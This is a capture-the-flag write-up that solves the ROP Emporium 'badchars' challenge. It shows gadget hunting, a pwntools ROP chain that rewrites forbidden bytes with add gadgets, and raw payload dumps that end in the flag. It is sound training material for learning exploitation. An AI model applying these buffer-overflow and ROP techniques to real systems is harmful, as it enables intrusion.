# badchars

The `badchars` executable politely tells us which characters it won't accept:

```sh
$ ./badchars
badchars by ROP Emporium
x86_64

badchars are: 'x', 'g', 'a', '.'
> AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA]
Thank you!
Segmentation fault         (core dumped) ./badchars
```

Unlike the typical binary that truncates input at a NULL `0x00` byte, this
challenge throws a monkey wrench by rejecting four printable characters:

| ASCII Character | Byte in Hexadecimal |
| ---             | ---                 |
| .               | 2e                  |
| a               | 61                  |
| g               | 67                  |
| x               | 78                  |

Based on the [challenge description](https://ropemporium.com/challenge/badchars.html),
the task is the same as `write4`: construct a ROP chain that will call
`print_file` on `flag.txt`. The trick will be to manipulate data to avoid bytes
that are taboo.

## Raw Materials

### Strings and XOR'ing

I ran `strings` on the binary, but nothing promising caught my eye. Then
`rabin2 -z` yielded a single result:

```sh
nth paddr      vaddr      len size section type  string
―――――――――――――――――――――――――――――――――――――――――――――――――――――――
0   0x000006c4 0x004006c4 11  12   .rodata ascii nonexistent
```

Although "nonexistent" is a potential source for the bad character "x", I am
more interested in the possibility of using it as an XOR key.

Look at these `ropper` results:

```sh
0x0000000000400628: xor byte ptr [r15], r14b; ret;
0x0000000000400629: xor byte ptr [rdi], dh; ret;
```

Before I even check their disassembly for bad characters, I want to see if
XOR'ing "nonexistent" with "flag.txt" would contain any bad bytes.

```python
$ python3
Python 3.14.10 (main, Oct 25 2026, 17:12:00) [GCC 16.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> thing1 = "nonexistent"
>>> thing2 = "flag.txt"
>>> for i, char in enumerate(thing2):
...     print(chr(ord(char) ^ ord(thing1[i])))
...




V




>>> chr(ord('n') ^ ord('f'))
'\x08'
>>> chr(ord('o') ^ ord('l'))
'\x03'
>>> chr(ord('n') ^ ord('a'))
'\x0f'
>>> chr(ord('e') ^ ord('g'))
'\x02'
>>> chr(ord('x') ^ ord('.'))
'V'
>>> chr(ord('i') ^ ord('t'))
'\x1d'
>>> chr(ord('s') ^ ord('x'))
'\x0b'
>>> chr(ord('t') ^ ord('t'))
'\x00'
```

There were some non-printable bytes, but it seems to me that we could probably
XOR the byte array `08030f02561d0b0065` with the string "nonexistent" to get
"flag.txt" plus a terminating NULL byte. That final `0x65` has an ASCII value of
"e", so XOR'ing it with itself will result in a NULL.

Running `objdump -M intel -d badchars | less` reveals that those nice `xor`
instructions live inside `usefulGadgets`. Even better, they do not contain the
bad bytes `2e`, `61`, `67`, or `78`.

```sh
0000000000400617 <usefulFunction>:
  400617:       55                      push   rbp
  400618:       48 89 e5                mov    rbp,rsp
  40061b:       bf c4 06 40 00          mov    edi,0x4006c4
  400620:       e8 eb fe ff ff          call   400510 <print_file@plt>
  400625:       90                      nop
  400626:       5d                      pop    rbp
  400627:       c3                      ret

0000000000400628 <usefulGadgets>:
  400628:       45 30 37                xor    BYTE PTR [r15],r14b
  40062b:       c3                      ret
  40062c:       45 00 37                add    BYTE PTR [r15],r14b
  40062f:       c3                      ret
  400630:       45 28 37                sub    BYTE PTR [r15],r14b
  400633:       c3                      ret
  400634:       4d 89 65 00             mov    QWORD PTR [r13+0x0],r12
  400638:       c3                      ret
  400639:       0f 1f 80 00 00 00 00    nop    DWORD PTR [rax+0x0]
```

The fact that the `xor` instructions use a `BYTE PTR` in the destination
operand is a little cumbersome; we can't XOR a string with a byte array all in
just one or two passes. (Now I'm less excited about XOR'ing against
"nonexistent".) The nice thing about the `sub` gadget, however, is that it
provides another means of arbitrarily tweaking a byte of interest.

### Chain Link Capacity

One wonders how large a ROP chain we'll be able to use. To measure the length of
the buffer overflow we are exploiting, I ran `strace ./badchars` and then held
down the `A` key.

```sh
write(1, "> ", 2> )                       = 2
read(0AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAa
, "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"..., 512) = 279
```

Apparently I fed it a string of 279 bytes, but the `write` syscall was prepared
to accept up to 512. That is a generous buffer to work with.

### More Gadgets

We'll need additional gadgets without bad bytes. At this point, I don't yet
trust ropper's `-b <bad bytes in hex>` flag, because
`ropper -b 2E616778 -f badchars` yielded 103 gadgets, the same as when I omitted
the `-b` option. To verify the flag had no effect -- as opposed to just
truncating some gadgets but having the same number of them -- I did this:

```sh
$ ropper -b 2E616778 -f badchars > nobad.txt
[INFO] Load gadgets for section: LOAD
[LOAD] loading... 100%
[LOAD] filtering badbytes... 100%
[LOAD] removing double gadgets... 100%
$ ropper -f badchars > withbad.txt
[INFO] Load gadgets for section: LOAD
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
$ diff nobad.txt withbad.txt
$ echo $?
0
```

I won't go so far as to claim that `ropper` is broken, because I could have
made an error. For the time being I will just check gadget addresses for
bad bytes with my eyeballs. Perhaps that flag only rules out gadget **code**
with bad bytes and not bad bytes within the **addresses** at which they reside?

To utilize our arbitrary write, we'll need `pop r12` and `pop r13` (or similar)
along with a writeable location, possibly in the `.data` section like the
previous exercise. Then to manipulate safe bytes into bad bytes, we also hope
to find `pop r14` and `pop r15` to setup our `xor` gadgets.

```sh
$ ropper -f badchars --search pop
[INFO] Load gadgets for section: LOAD
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop

[INFO] File: badchars
0x000000000040069c: pop r12; pop r13; pop r14; pop r15; ret;
0x000000000040069e: pop r13; pop r14; pop r15; ret;
0x00000000004006a0: pop r14; pop r15; ret;
0x00000000004006a2: pop r15; ret;
0x000000000040057b: pop rbp; mov edi, 0x601038; jmp rax;
0x000000000040057b: pop rbp; mov edi, 0x601038; jmp rax; nop dword ptr [rax + rax]; pop rbp; ret;
0x00000000004005bd: pop rbp; mov edi, 0x601038; jmp rax; nop dword ptr [rax]; pop rbp; ret;
0x000000000040069b: pop rbp; pop r12; pop r13; pop r14; pop r15; ret;
0x000000000040069f: pop rbp; pop r14; pop r15; ret;
0x0000000000400588: pop rbp; ret;
0x00000000004006a3: pop rdi; ret;
0x00000000004006a1: pop rsi; pop r15; ret;
0x000000000040069d: pop rsp; pop r13; pop r14; pop r15; ret;
```

Let's take stock of which registers I can `pop` addresses into and whether the
gadget addresses contain bad bytes.

| Address | Contains Bad Bytes? | Desirable Register(s) to Pop |
| ---     | ---                 | ---                           |
| 40069c  | No                  | r12, r13, r14, r15            |
| 40069e  | No                  |      r13, r14, r15            |
| 4006a0  | No                  |           r14, r15            |
| 4006a2  | No                  |                r15            |
| 4006a3  | No                  | rdi                           |

The first four look like enough to meet our needs to setup arbitrary writes. The
third from the bottom will let us pass our "flag.txt" string as the first (and
only) parameter to `print_file()`.

### Where to Write?

Once again `readelf -S badchars` offers us 16 bytes of writeable memory:

```sh
  [23] .data             PROGBITS         0000000000601028  00001028
       0000000000000010  0000000000000000  WA       0     0     8
  [24] .bss              NOBITS           0000000000601038  00001038
       0000000000000008  0000000000000000  WA       0     0     1
```

## Building the Exploit

With raw materials that appear sufficient to make this work, we'll piece
together a ROP chain and document anything noteworthy that goes right or wrong.

As an intermediate step, I wrote the following ROP chain as a sanity check that
I could pass a nearly correct string to `print_file()`, similar to the previous
exercise:

```python
    OFFSET = 40
    SAFE_STR = b"flAG*tXt"  # four bytes are mangled: ag.x
    WRITE_QUAD = 0x400634   # mov [r13],r12; ret
    CALL_PRINT = 0x400620   # call print_file@plt
    W_MEM = 0x601028        # .data section
    POP4 = 0x40069c         # pop r12; pop r13; pop r14; pop r15; ret
    POP_ARG1 = 0x4006a3     # pop rdi; ret
    PAD = 0xFF

    payload = b"A" * OFFSET
    payload += (
        # Pop args into r12 - r15
        p64(POP4) + SAFE_STR + p64(W_MEM) + p64(PAD) + p64(PAD) +
        # Execute the arbitrary write
        p64(WRITE_QUAD) +
        # Pass the path string and call print_file()
        p64(POP_ARG1) + p64(W_MEM) + p64(CALL_PRINT)
    )
```

As I'd hoped, it did attempt to open the mangled file path:

```sh
[+] Starting local process './badchars': pid 47891
[*] Switching to interactive mode
[*] Process './badchars' stopped with exit code 1 (pid 47891)
Thank you!
Failed to open file: flAG*tXt
[*] Got EOF while reading in interactive
```

Next, we'll see about converting the "A" to "a", "G" to "g", "*" to "." and "X"
to "x" using `xor`, `add`, or `sub` gadgets.

### Lowercasing the "A"

Glancing at an ASCII chart, the distance from "A" (0x41) to the bad character
"a" (0x61) is 0x20. Since we have an `add` gadget, I'll try using that.

I replaced the junk padding values in `r14` and `r15` with the address of the
"A" and the immediate value `0x20` and called the `add` gadget.

It worked! I didn't even have to verify in a debugger.

```sh
Failed to open file: flaG*tXt
```

One bad character has been successfully dealt with.

### Lowercasing the "G"

First we'll try the easiest possible thing: reusing the `add` gadget, but first
pop a different address into `r15` so it points to "G". The value to add, 0x20
has not changed because we're still converting to lowercase.

That went well:

```sh
Failed to open file: flag*tXt
```

Two bad characters down. Two to go.

### Dismembering an Asterisk

Returning to an ASCII table, "*" (0x2a) comes before "." (0x2e). We'll use the
`add` gadget yet again, but add 0x04 to the address of the asterisk character.

```sh
Failed to open file: flag.tXt
```

Just one character to go, and we have an established pattern for converting
arbitrary ASCII characters to lowercase.

### Lowercasing the "X"

With two gadgets -- one that pops values into `r14` and `r15`, the other `add`
-- we should be able to close the book on this challenge.

Or not. I was cocky, but now I've been humbled:

```sh
$ python3 exploit.py
[*] '/home/------/rop_emporium_all_challenges/05_badchars/badchars'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
[-] bad character detected: 2e at offset 168
[*] Payload Length: 208
[*] Payload:        b'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x9c\x06@\x00\x00\x00\x00\x00flAG*tXt(\x10`\x00\x00\x00\x00\x00 \x00\x00\x00\x00\x00\x00\x00*\x10`\x00\x00\x00\x00\x004\x06@\x00\x00\x00\x00\x00,\x06@\x00\x00\x00\x00\x00\xa2\x06@\x00\x00\x00\x00\x00+\x10`\x00\x00\x00\x00\x00,\x06@\x00\x00\x00\x00\x00\xa0\x06@\x00\x00\x00\x00\x00\x04\x00\x00\x00\x00\x00\x00\x00,\x10`\x00\x00\x00\x00\x00,\x06@\x00\x00\x00\x00\x00\xa0\x06@\x00\x00\x00\x00\x00 \x00\x00\x00\x00\x00\x00\x00.\x10`\x00\x00\x00\x00\x00,\x06@\x00\x00\x00\x00\x00\xa3\x06@\x00\x00\x00\x00\x00(\x10`\x00\x00\x00\x00\x00 \x06@\x00\x00\x00\x00\x00'
[+] Starting local process './badchars': pid 58377
[*] Switching to interactive mode
[*] Process './badchars' stopped with exit code 1 (pid 58377)
Thank you!
Failed to open file: flag.tXt
[*] Got EOF while reading in interactive
```

How did the `add` gadget serve me faithfully three times in a row and then just
stop working? The path still has the capital "X" in "flag.tXt". I ran it through
a debugger and re-read the code, before realizing the answer was in plain sight:
`[-] bad character detected: 2e at offset 168`. I'm sure glad I added that
check!

This was a problem I ended up solving in *MS Calculator*. 168 minus the 40 bytes
of "A" equals 128. 128 divided by 8 (the number of bytes in a 64-bit address)
is 16. Then I counted the links in the ROP chain `p64(POP4)`, `SAFE_STR`, etc.
The culprit lay hidden in the 17th item, `p64(CHAR4)` the address of the "X"
character I had written to the `.data` section. The exploit script calculated it
thus: `CHAR4 = W_MEM + 6` where `W_MEM = 0x601028`.

Placing *Calculator* into Programmer mode, I added 6 to 0x601028 and found the
problem: `0x60102e`. That last byte was identical to the forbidden period `.`
character.

My mind first jumped to convoluted possibilities and thinking about what
additional gadgets to look for. Then I tried the laziest possible approach: I
knew there was a gap in the offsets to characters because "t" in "flag.txt" did
not require modification. So, I made a single change, `W_MEM = 0x601029`,
crossed my fingers, and got the flag:

```sh
$ python3 exploit.py
[*] '/home/------/rop_emporium_all_challenges/05_badchars/badchars'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
[*] Payload Length: 208
[*] Payload:        b'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x9c\x06@\x00\x00\x00\x00\x00flAG*tXt)\x10`\x00\x00\x00\x00\x00 \x00\x00\x00\x00\x00\x00\x00+\x10`\x00\x00\x00\x00\x004\x06@\x00\x00\x00\x00\x00,\x06@\x00\x00\x00\x00\x00\xa2\x06@\x00\x00\x00\x00\x00,\x10`\x00\x00\x00\x00\x00,\x06@\x00\x00\x00\x00\x00\xa0\x06@\x00\x00\x00\x00\x00\x04\x00\x00\x00\x00\x00\x00\x00-\x10`\x00\x00\x00\x00\x00,\x06@\x00\x00\x00\x00\x00\xa0\x06@\x00\x00\x00\x00\x00 \x00\x00\x00\x00\x00\x00\x00/\x10`\x00\x00\x00\x00\x00,\x06@\x00\x00\x00\x00\x00\xa3\x06@\x00\x00\x00\x00\x00)\x10`\x00\x00\x00\x00\x00 \x06@\x00\x00\x00\x00\x00'
[+] Starting local process './badchars': pid 62460
[*] Switching to interactive mode
Thank you!
ROPE{a_placeholder_32byte_flag!}
[*] Got EOF while reading in interactive
$
```

## Epilog

This has been my favorite ROP Emporium challenge so far. The pieces all made
sense; it just took some legwork to implement them. Years ago I took the
[Offensive Security](https://www.offsec.com/) course "Penetration Testing with
Kali Linux", so the concept of bad characters was familiar.

The challenge description suggested writing a helper function "that takes as
parameters a string, a desired location in memory and an array of badchars." I
considered that, but opted not to. That sounds like a useful exercise for a
meatier challenge in the future.
